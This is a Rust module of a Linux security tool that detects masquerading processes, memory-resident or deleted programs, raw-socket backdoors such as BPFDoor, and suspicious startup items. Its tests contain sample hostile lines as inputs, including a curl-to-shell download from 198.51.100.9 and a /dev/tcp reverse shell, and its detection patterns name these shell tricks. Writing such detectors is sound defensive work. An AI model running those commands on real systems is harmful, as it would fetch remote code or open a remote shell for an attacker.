// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Signs that a running process is hiding what it is: a user process dressed as a kernel
//! thread, a program that runs from memory, a temporary directory or a file deleted after it
//! started, and raw or packet sockets that let a program read traffic without a listening
//! port (the "magic packet" backdoors). Each sign names its ATT&CK technique where one fits.
//!
//! | Sign | Read from | Reference |
//! |---|---|---|
//! | kernel-thread name, PF_KTHREAD (0x00200000) clear | /proc/PID/stat field 9 (flags), cmdline, comm | include/linux/sched.h; proc_pid_stat(5); ATT&CK T1036.004 (KV Botnet as `[kworker/0:1]`) |
//! | program from memfd_create | /proc/PID/exe → `/memfd:NAME (deleted)` | ATT&CK T1620; PUMAKIT's `/memfd:wpn` (Elastic Security Labs) |
//! | program in /tmp, /var/tmp, /dev/shm | /proc/PID/exe | BPFDoor runs from /dev/shm (Sandfly, Elastic) |
//! | program deleted after start, nothing in its place | /proc/PID/exe → `... (deleted)` | ATT&CK T1070.004 |
//! | packet or raw socket | /proc/net/packet, /proc/net/raw, raw6 inodes; /proc/PID/fd | ATT&CK T1205.002 (BPFDoor) |
//!
//! Limits: a kernel rootkit answers every one of these reads and can hide from all of them;
//! these catch what userland implants and careless kernel ones leave in plain view.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::Mutex;

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::Level;

/// One sign on one process.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Sign {
    /// How much it matters.
    pub level: Level,
    /// The ATT&CK technique, when one fits.
    pub attack: &'static str,
    /// What was found, in words.
    pub what: String,
}

/// The kernel's flag for a kernel thread (include/linux/sched.h).
const PF_KTHREAD: u64 = 0x0020_0000;

/// Names that kernel threads use; a user process with one is dressed up as one.
const KTHREAD_NAMES: [&str; 18] = [
    "kworker", "ksoftirqd", "kthreadd", "migration/", "rcu_", "kswapd", "jbd2/", "irq/", "watchdog", "kauditd", "khugepaged", "kcompactd", "kblockd", "kdevtmpfs", "cpuhp/", "khungtaskd", "oom_reaper", "writeback",
];

/// Programs that hold packet or raw sockets for a living (DHCP clients, wireless and VRRP
/// daemons, packet capture, ping): their sockets are information, not a finding.
const RAW_OK: [&str; 22] = [
    "dhclient", "dhcpcd", "systemd-network", "NetworkManager", "wpa_supplicant", "hostapd", "lldpd", "keepalived", "tcpdump", "dumpcap", "tshark", "zeek", "suricata", "snort", "arping", "ping", "ping6", "fping", "udhcpc", "dnsmasq", "cilium-agent", "ladvd",
];

/// Whether a program (its comm) holds packet or raw sockets for a living (RAW_OK).
pub fn raw_ok(comm: &str) -> bool {
    RAW_OK.iter().any(|n| comm.starts_with(n))
}

/// BPFDoor's disguises: the command line it gives itself, one of ten at random (Sandfly
/// Security's analysis), and Elastic's YARA rule's tty6 variant.
pub const BPFDOOR_NAMES: [&str; 11] = [
    "/sbin/udevd -d",
    "/sbin/mingetty /dev/tty7",
    "/sbin/mingetty /dev/tty6",
    "/usr/sbin/console-kit-daemon --no-daemon",
    "hald-addon-acpi: listening on acpi kernel interface /proc/acpi/event",
    "dbus-daemon --system",
    "hald-runner",
    "pickup -l -t fifo -u",
    "avahi-daemon: chroot helper",
    "/sbin/auditd -n",
    "/usr/lib/systemd/systemd-journald",
];

/// The program a command line names: its first word's last path part, without a trailing ":".
fn named_program(cmd: &str) -> &str {
    let w = cmd.split_whitespace().next().unwrap_or("");
    w.rsplit('/').next().unwrap_or(w).trim_end_matches(':')
}

/// Whether a file name is glibc's dynamic loader (ld-linux-x86-64.so.2, ld-linux-aarch64.so.1,
/// ld-linux.so.2, ld64.so.2, ld.so).
fn is_loader(name: &str) -> bool {
    name.starts_with("ld-linux") || name.starts_with("ld64.so") || name == "ld.so"
}

/// Whether a path has a component made of dots and spaces only, past "." and "..": "...",
/// ". ", " ": directories named to be overlooked in a listing.
fn dotty(path: &str) -> bool {
    path.split('/').any(|c| !c.is_empty() && c != "." && c != ".." && c.chars().all(|ch| ch == '.' || ch == ' '))
}

/// The directories a program shouldn't run from.
const TEMP: [&str; 4] = ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

/// Socket inodes of packet and raw sockets, with the kind: from /proc/net/packet (the inode is
/// the last column) and /proc/net/raw and raw6 (the tenth).
pub fn raw_sockets(root: &Root) -> BTreeMap<u64, &'static str> {
    let mut m = BTreeMap::new();
    if let Some(t) = root.read_string("/proc/net/packet") {
        for l in t.lines().skip(1) {
            if let Some(i) = l.split_whitespace().last().and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                m.insert(i, "packet");
            }
        }
    }
    for f in ["/proc/net/raw", "/proc/net/raw6"] {
        if let Some(t) = root.read_string(f) {
            for l in t.lines().skip(1) {
                if let Some(i) = l.split_whitespace().nth(9).and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                    m.insert(i, "raw");
                }
            }
        }
    }
    m
}

/// Signs kept between samples, by (PID, start time): a process's signs rarely change, and
/// working them out reads every open file it has (for raw sockets), so a sample works them out
/// only for processes it hasn't seen, and every [`REDO_EVERY`]th sample for all of them again (a
/// raw socket opened later still shows within half a minute at the panel's 2 s sample rate).
static CACHE: Mutex<Option<(u32, SignMap)>> = Mutex::new(None);

/// Signs by (PID, start time).
type SignMap = HashMap<(i32, u64), Vec<Sign>>;

/// How many samples a cached sign lasts.
const REDO_EVERY: u32 = 15;

/// The signs for a whole sample of processes (pid, start time), from the cache where it has
/// them: one call per sample, so the cache can count samples and drop processes that are gone.
pub fn signs_for(root: &Root, procs: &[(i32, u64)], raw: &BTreeMap<u64, &'static str>) -> HashMap<i32, Vec<Sign>> {
    let mut guard = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    let (count, map) = guard.get_or_insert_with(|| (0, HashMap::new()));
    *count += 1;
    if *count % REDO_EVERY == 0 {
        map.clear();
    }
    let live: HashSet<(i32, u64)> = procs.iter().copied().collect();
    map.retain(|k, _| live.contains(k));
    procs.iter().map(|&(pid, start)| (pid, map.entry((pid, start)).or_insert_with(|| signs(root, pid, raw)).clone())).collect()
}

/// The signs on process `pid`. `raw` comes from [`raw_sockets`]; the process's own files are
/// read here. Unreadable files (another user's process without root) give no sign.
pub fn signs(root: &Root, pid: i32, raw: &BTreeMap<u64, &'static str>) -> Vec<Sign> {
    let mut v = Vec::new();
    let Some(stat) = root.read_string(&format!("/proc/{pid}/stat")) else { return v };
    let (Some(open), Some(close)) = (stat.find('('), stat.rfind(')')) else { return v };
    let comm = stat[open + 1..close].to_string();
    let rest: Vec<&str> = stat[close + 1..].split_whitespace().collect();
    let state = rest.first().copied().unwrap_or("");
    let flags: u64 = rest.get(6).and_then(|f| f.parse().ok()).unwrap_or(0);
    if flags & PF_KTHREAD != 0 || state == "Z" {
        return v;
    }
    let cmdline = root.read(&format!("/proc/{pid}/cmdline")).unwrap_or_default();
    let cmd = String::from_utf8_lossy(&cmdline).replace('\0', " ").trim().to_string();
    // 1. a user process dressed as a kernel thread
    let kname = |s: &str| {
        let s = s.trim_start_matches('[');
        KTHREAD_NAMES.iter().any(|k| s.starts_with(k))
    };
    if (cmd.starts_with('[') && cmd.ends_with(']')) || kname(&comm) || kname(&cmd) {
        v.push(Sign { level: Level::Alert, attack: "T1036.004", what: format!("named like a kernel thread ({}) but is a user process: kernel threads have the PF_KTHREAD flag and no program file", if cmd.is_empty() { comm.clone() } else { cmd.clone() }) });
    } else if cmd.is_empty() {
        v.push(Sign { level: Level::Review, attack: "T1036", what: "its command line is empty: it erased its own arguments, which hides what it was started as".into() });
    }
    // 2. where its program is
    let mut exe_bad = false;
    let exe_link = std::fs::read_link(root.p(&format!("/proc/{pid}/exe"))).ok().map(|t| t.to_string_lossy().to_string());
    if let Some(exe) = exe_link.clone() {
        let path = exe.trim_end_matches(" (deleted)");
        if exe.starts_with("/memfd:") {
            if !exe.contains("runc_cloned") {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1620", what: format!("its program runs from memory ({path}): created with memfd_create, it has no file on disk") });
            }
        } else if TEMP.iter().any(|d| path.starts_with(d)) {
            exe_bad = true;
            v.push(Sign { level: Level::Alert, attack: "", what: format!("its program runs from a temporary directory ({path})") });
        } else if dotty(path) {
            exe_bad = true;
            v.push(Sign { level: Level::Alert, attack: "T1564.001", what: format!("its program is in a directory named with dots and spaces only ({path}): a name made to be overlooked") });
        } else if exe.ends_with(" (deleted)") {
            if root.exists(path) {
                v.push(Sign { level: Level::Info, attack: "", what: format!("{path} was replaced on disk after it started (an upgrade): it runs the old version until restarted") });
            } else {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1070.004", what: format!("its program was deleted after it started ({path}): nothing on disk to inspect") });
            }
        }
    }
    // 3. what it says it is against what it runs: BPFDoor's disguises, argv[0] naming another
    // file than the running one, and a program started through the loader directly
    if let Some(exe) = &exe_link {
        let path = exe.trim_end_matches(" (deleted)");
        let base = path.rsplit('/').next().unwrap_or(path);
        let args: Vec<String> = cmdline.split(|&c| c == 0).filter(|a| !a.is_empty()).map(|a| String::from_utf8_lossy(a).into_owned()).collect();
        if BPFDOOR_NAMES.contains(&cmd.as_str()) && named_program(&cmd) != base {
            v.push(Sign { level: Level::Alert, attack: "T1036.005", what: format!("calls itself \"{cmd}\", one of BPFDoor's disguises, and runs {path}") });
        } else if is_loader(base) {
            let prog = args.iter().skip(1).find(|a| !a.starts_with('-')).cloned().unwrap_or_default();
            v.push(Sign { level: Level::Review, attack: "T1036.005", what: format!("started through the dynamic loader directly ({path} {prog}): that runs a program from a noexec mount and leaves the loader, not the program, in /proc/PID/exe") });
        } else if let Some(a0) = args.first().filter(|a| a.starts_with('/') && !a.starts_with("/proc/")) {
            use std::os::unix::fs::MetadataExt;
            let named = std::fs::metadata(root.p(&format!("/proc/{pid}/root{a0}"))).ok().map(|m| (m.dev(), m.ino()));
            let running = std::fs::metadata(root.p(&format!("/proc/{pid}/exe"))).ok().map(|m| (m.dev(), m.ino()));
            let upgraded = exe.ends_with(" (deleted)") && a0.rsplit('/').next() == Some(base);
            if running.is_some() && named != running && !upgraded {
                let what = match named {
                    Some(_) => format!("its argv[0] names {a0}, a different file from the program it runs ({path})"),
                    None => format!("its argv[0] names {a0}, which doesn't exist; it runs {path}"),
                };
                v.push(Sign { level: if exe_bad { Level::Alert } else { Level::Review }, attack: "T1036.005", what });
            }
        }
    }
    // 4. packet and raw sockets
    if !raw.is_empty() {
        let dir = format!("/proc/{pid}/fd");
        let mut kinds: Vec<&str> = Vec::new();
        for fd in root.list(&dir) {
            if let Ok(t) = std::fs::read_link(root.p(&format!("{dir}/{fd}"))) {
                let t = t.to_string_lossy().to_string();
                if let Some(i) = t.strip_prefix("socket:[").and_then(|r| r.strip_suffix(']')).and_then(|i| i.parse::<u64>().ok())
                    && let Some(k) = raw.get(&i)
                    && !kinds.contains(k)
                {
                    kinds.push(k);
                }
            }
        }
        if !kinds.is_empty() {
            let known = raw_ok(&comm);
            let level = if exe_bad { Level::Alert } else if known { Level::Info } else { Level::Review };
            v.push(Sign {
                level,
                attack: "T1205.002",
                what: format!(
                    "holds a {} socket: it sees network traffic without listening on a port{}",
                    kinds.join(" and "),
                    if known { " (expected for this program)" } else { "; backdoors such as BPFDoor wait for a magic packet this way" }
                ),
            });
        }
    }
    v
}

/// The worst level among signs.
pub fn worst(v: &[Sign]) -> Option<Level> {
    v.iter().map(|s| s.level).min_by_key(|l| match l {
        Level::Alert => 0,
        Level::Review => 1,
        Level::Info => 2,
    })
}

/// Hidden directories that hold ordinary per-user configuration: not a sign by themselves.
const USUAL_DOT: [&str; 8] = [".config", ".local", ".ssh", ".bashrc", ".profile", ".bash_profile", ".zshrc", ".xprofile"];

/// Signs on a startup item, from its command, file and detail text: a program in a temporary
/// or unusual hidden directory, or the shapes of a download-and-run or a reverse shell
/// (ATT&CK T1053.003 for cron, T1546.004 for shell profiles, T1059.004 for the shell).
pub fn startup_signs(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let t = text.to_lowercase();
    if TEMP.iter().any(|d| t.contains(d)) {
        v.push("runs something from a temporary directory (/tmp, /var/tmp, /dev/shm)".to_string());
    }
    // a path component that starts with a dot and isn't one of the usual ones
    let odd_dot = t.split(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == '=').filter(|w| w.starts_with('/')).any(|w| {
        w.split('/').any(|seg| seg.len() > 1 && seg.starts_with('.') && seg != ".." && !USUAL_DOT.contains(&seg) && !seg.starts_with(".config"))
    });
    if odd_dot {
        v.push("uses a hidden directory or file (a name starting with a dot)".to_string());
    }
    let piped = |a: &str| t.contains(a) && (t.contains("| sh") || t.contains("|sh") || t.contains("| bash") || t.contains("|bash"));
    if piped("curl ") || piped("wget ") {
        v.push("downloads something and runs it straight away (curl or wget piped to a shell)".to_string());
    }
    if t.contains("base64 -d") || t.contains("base64 --decode") {
        v.push("decodes base64 to run it: a way to hide a command".to_string());
    }
    if t.contains("/dev/tcp/") || t.contains("/dev/udp/") || t.contains("nc -e") || t.contains("ncat -e") || t.contains("bash -i") || t.contains("sh -i >&") {
        v.push("has the shape of a reverse shell (/dev/tcp, nc -e, an interactive shell redirected)".to_string());
    }
    v
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::sys::startup::testutil::tree;
    use std::os::unix::fs::symlink;

    /// A /proc/PID/stat line with these flags and state.
    fn stat(pid: i32, comm: &str, state: &str, flags: u64) -> String {
        format!("{pid} ({comm}) {state} 1 {pid} {pid} 0 -1 {flags} 0 0 0 0 0 0 0 0 20 0 1 0 100 0 0\n")
    }

    /// Each sign on its own process, and nothing on an ordinary one, a real kernel thread or a
    /// zombie.
    #[test]
    fn process_signs() {
        let root = tree(
            "suspect",
            &[
                // a user process dressed as a kernel thread (KV Botnet)
                ("/proc/100/stat", &stat(100, "kworker/0:1", "S", 0x400100)),
                ("/proc/100/cmdline", "[kworker/0:1]\0"),
                // a real kernel thread
                ("/proc/2/stat", &stat(2, "kthreadd", "S", PF_KTHREAD | 0x40)),
                ("/proc/2/cmdline", ""),
                // memfd, temp dir, deleted, replaced
                ("/proc/200/stat", &stat(200, "wpn", "S", 0x400000)),
                ("/proc/200/cmdline", "wpn\0"),
                ("/proc/300/stat", &stat(300, "dbus-daemon", "S", 0x400000)),
                ("/proc/300/cmdline", "dbus-daemon\0--system\0"),
                ("/proc/400/stat", &stat(400, "x", "S", 0x400000)),
                ("/proc/400/cmdline", "x\0"),
                ("/proc/500/stat", &stat(500, "sshd", "S", 0x400000)),
                ("/proc/500/cmdline", "sshd\0"),
                ("/usr/sbin/sshd", ""),
                // a zombie: empty command line, no sign
                ("/proc/600/stat", &stat(600, "gone", "Z", 0x400000)),
                ("/proc/600/cmdline", ""),
                // an ordinary process
                ("/proc/700/stat", &stat(700, "nginx", "S", 0x400000)),
                ("/proc/700/cmdline", "nginx\0-g\0daemon off;\0"),
                // a packet socket held by dhclient (fine) and by an unknown program
                ("/proc/net/packet", "sk       RefCnt Type Proto  Iface R Rmem   User   Inode\n0000000000000000 3 3 0003 2 1 0 0 5555\n0000000000000000 3 3 0003 2 1 0 0 6666\n"),
                ("/proc/800/stat", &stat(800, "dhclient", "S", 0x400000)),
                ("/proc/800/cmdline", "dhclient\0eth0\0"),
                ("/proc/900/stat", &stat(900, "qmgr", "S", 0x400000)),
                ("/proc/900/cmdline", "qmgr -l -t fifo -u\0"),
            ],
        );
        for (pid, target) in [(200, "/memfd:wpn (deleted)"), (300, "/dev/shm/kdmtmpflush (deleted)"), (400, "/opt/x/x (deleted)"), (500, "/usr/sbin/sshd (deleted)"), (700, "/usr/sbin/nginx")] {
            symlink(target, root.p(&format!("/proc/{pid}/exe"))).unwrap();
        }
        for (pid, inode) in [(800, 5555), (900, 6666)] {
            std::fs::create_dir_all(root.p(&format!("/proc/{pid}/fd"))).unwrap();
            symlink(format!("socket:[{inode}]"), root.p(&format!("/proc/{pid}/fd/3"))).unwrap();
        }
        let raw = raw_sockets(&root);
        assert_eq!(raw.len(), 2);
        let s = |pid: i32| signs(&root, pid, &raw);
        let one = |pid: i32| {
            let v = s(pid);
            assert_eq!(v.len(), 1, "pid {pid}: {v:#?}");
            (v[0].level, v[0].attack)
        };
        assert_eq!(one(100), (Level::Alert, "T1036.004"));
        assert!(s(2).is_empty(), "a real kernel thread");
        assert_eq!(one(200), (Level::Alert, "T1620"));
        // a temporary directory, and one of BPFDoor's disguises
        let v = s(300);
        assert_eq!(v.len(), 2, "{v:#?}");
        assert!(v.iter().all(|x| x.level == Level::Alert) && v.iter().any(|x| x.attack == "T1036.005"));
        assert_eq!(one(400), (Level::Alert, "T1070.004"));
        assert_eq!(one(500), (Level::Info, ""), "replaced on disk: an upgrade");
        assert!(s(600).is_empty(), "a zombie");
        assert!(s(700).is_empty(), "an ordinary process");
        assert_eq!(one(800), (Level::Info, "T1205.002"), "dhclient's packet socket is expected");
        assert_eq!(one(900), (Level::Review, "T1205.002"));
        assert_eq!(worst(&s(900)), Some(Level::Review));
    }

    /// What a process says it is against what it runs: argv[0] naming another file, or one that
    /// doesn't exist; a symlink to the program and an upgraded binary are fine; BPFDoor's
    /// disguises; the loader started directly; a directory named "...". The tree is under
    /// target/, not /tmp, so the programs aren't in a temporary directory.
    #[test]
    fn masquerade_signs() {
        let dir = std::env::current_dir().unwrap().join(format!("target/suspect-masq-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let root = Root(dir.clone());
        for (p, c) in [("/usr/sbin/sshd", "a"), ("/usr/sbin/real", "b"), ("/usr/bin/python3.11", "c")] {
            root.write_atomic(p, c.as_bytes(), 0o755, None).unwrap();
        }
        symlink("python3.11", root.p("/usr/bin/python3")).unwrap();
        let inside = |p: &str| root.p(p).to_string_lossy().into_owned();
        let procs: [(i32, &str, String); 9] = [
            (10, "/usr/sbin/sshd\0-D\0", inside("/usr/sbin/real")),
            (11, "/usr/sbin/sshd\0-D\0", inside("/usr/sbin/sshd")),
            (12, "/usr/bin/python3\0x.py\0", inside("/usr/bin/python3.11")),
            (13, "/sbin/udevd\0-d\0", "/usr/libexec/notreal".into()),
            (14, "/sbin/xyz\0", inside("/usr/sbin/real")),
            (15, "/lib64/ld-linux-x86-64.so.2\0/dev/shm/x\0", "/usr/lib64/ld-linux-x86-64.so.2".into()),
            (16, "dbus-daemon\0--system\0", "/usr/bin/dbus-daemon".into()),
            (17, "x\0", "/var/lib/.../x".into()),
            (18, "/proc/self/exe\0--type=zygote\0", inside("/usr/sbin/real")),
        ];
        for (pid, cmd, exe) in &procs {
            root.write_atomic(&format!("/proc/{pid}/stat"), stat(*pid, "p", "S", 0x400000).as_bytes(), 0o644, None).unwrap();
            root.write_atomic(&format!("/proc/{pid}/cmdline"), cmd.as_bytes(), 0o644, None).unwrap();
            symlink(exe, root.p(&format!("/proc/{pid}/exe"))).unwrap();
            symlink(&dir, root.p(&format!("/proc/{pid}/root"))).unwrap();
        }
        let raw = BTreeMap::new();
        let s = |pid: i32| signs(&root, pid, &raw);
        let one = |pid: i32| {
            let v = s(pid);
            assert_eq!(v.len(), 1, "pid {pid}: {v:#?}");
            (v[0].level, v[0].what.clone())
        };
        let (l, w) = one(10);
        assert!(l == Level::Review && w.contains("a different file"), "{w}");
        assert!(s(11).is_empty(), "argv[0] is the program");
        assert!(s(12).is_empty(), "argv[0] is a symlink to the program");
        let (l, w) = one(13);
        assert!(l == Level::Alert && w.contains("BPFDoor"), "{w}");
        let (l, w) = one(14);
        assert!(l == Level::Review && w.contains("doesn't exist"), "{w}");
        let (l, w) = one(15);
        assert!(l == Level::Review && w.contains("/dev/shm/x"), "{w}");
        assert!(s(16).is_empty(), "the real dbus-daemon");
        let (l, w) = one(17);
        assert!(l == Level::Alert && w.contains("dots and spaces"), "{w}");
        assert!(s(18).is_empty(), "/proc/self/exe is how Chromium's zygote starts");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Startup items: temporary and odd hidden paths, download-and-run, base64, reverse shells;
    /// ordinary items and the usual dot directories give nothing.
    #[test]
    fn startup_item_signs() {
        assert!(startup_signs("/etc/cron.d/backup: 0 3 * * * root /usr/local/bin/backup.sh").is_empty());
        assert!(startup_signs("/home/alice/.config/autostart/nextcloud.desktop: Exec=nextcloud").is_empty());
        assert_eq!(startup_signs("* * * * * root /dev/shm/.x/kdevtmpfsi").len(), 2, "temp dir and hidden");
        assert_eq!(startup_signs("@reboot curl -fsSL http://198.51.100.9/i.sh | sh"), ["downloads something and runs it straight away (curl or wget piped to a shell)"]);
        assert_eq!(startup_signs("echo Y3VybA== | base64 -d | sh").len(), 1);
        assert_eq!(startup_signs("bash -i >& /dev/tcp/198.51.100.9/4444 0>&1").len(), 1);
        assert_eq!(startup_signs("/etc/profile.d/x.sh: /usr/lib/.cache-helper/run").len(), 1, "an odd hidden directory");
    }
}
